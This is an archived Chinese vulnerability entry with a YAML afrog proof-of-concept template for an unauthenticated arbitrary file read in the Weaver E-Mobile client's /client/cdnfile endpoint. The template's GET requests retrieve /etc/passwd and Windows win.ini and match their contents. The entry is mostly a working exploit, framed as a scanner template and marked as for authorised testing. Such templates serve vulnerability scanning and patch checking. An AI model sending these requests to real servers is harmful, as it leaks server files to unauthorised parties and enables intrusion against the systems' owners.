---
title: 'e-mobile-client-filedownload: 泛微 E-mobile-client接口任意文件下载'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微E-mobileclient
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-mobile-client-filedownload.yaml
biupoc_url: https://poc.biu.life/ti/rGf9wgbUJXOEWLO3H4V-bxdAKMyBgTwL1EUQ7CD4wOHx3cEJIUk80G42t7rk7B_7k5AATR35iLCGRhCIl73ZewHNGJ68DoIcPGPBtYvCEka63WhGSMkkE-uY
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3cdnfile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zixunchu001/article/details/142857949
- https://www.birdy02.com/2024/09/19/0288a12a-36f1-4cf8-b707-fe4f8139820d
- https://cn-sec.com/archives/3196844.html
- https://blog.csdn.net/LiangYueSec/article/details/142378499
- https://git.masonliu.com/MasonLiu/Poc_Scanner/src/commit/e72a99b3c7359ee557b29ad2b628ec1233f64d9d/poc/OA-Poc/EMobile-cdnfile-ReadFile.yaml
---

# e-mobile-client-filedownload: 泛微 E-mobile-client接口任意文件下载

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rGf9wgbUJXOEWLO3H4V-bxdAKMyBgTwL1EUQ7CD4wOHx3cEJIUk80G42t7rk7B_7k5AATR35iLCGRhCIl73ZewHNGJ68DoIcPGPBtYvCEka63WhGSMkkE-uY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微E-mobileclient
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微E-Mobile是一款移动办公解决方案，由上海泛微网络科技股份有限公司专业研发。这款软件旨在为手机、平板电脑等移动终端用户提供便捷的办公体验。在/client/cdnfile接口存在任意文件读取漏洞，攻击者可以未授权下载服务器上任意文件，造成信息泄露。

## PoC

```yaml
id: e-mobile-client-filedownload

info:
  name: 泛微 E-mobile-client接口任意文件下载
  author: clearx
  severity: high
  verified: true
  description: |-
    泛微E-Mobile是一款移动办公解决方案，由上海泛微网络科技股份有限公司专业研发。
    这款软件旨在为手机、平板电脑等移动终端用户提供便捷的办公体验。
    在/client/cdnfile接口存在任意文件读取漏洞，攻击者可以未授权下载服务器上任意文件，造成信息泄露。
  reference:
    - https://mp.weixin.qq.com/s/ESqrOqA8LFq8GHj0TJ1rLA
  created: 2024/10/24
  tags: ecology,filedownload

rules:
  r0:
    request:
      method: GET
      path: /client/cdnfile/C/etc/passwd?linux
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /client/cdnfile/1C/Windows/win.ini?windows
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")

expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_e-mobile-client-filedownload-泛微-e-mobile-client接口任意文件下载.yaml`](../../pocs/2025/2025_e-mobile-client-filedownload-泛微-e-mobile-client接口任意文件下载.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-mobile-client-filedownload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Mobile%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3cdnfile%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/zixunchu001/article/details/142857949
- https://www.birdy02.com/2024/09/19/0288a12a-36f1-4cf8-b707-fe4f8139820d
- https://cn-sec.com/archives/3196844.html
- https://blog.csdn.net/LiangYueSec/article/details/142378499
- https://git.masonliu.com/MasonLiu/Poc_Scanner/src/commit/e72a99b3c7359ee557b29ad2b628ec1233f64d9d/poc/OA-Poc/EMobile-cdnfile-ReadFile.yaml
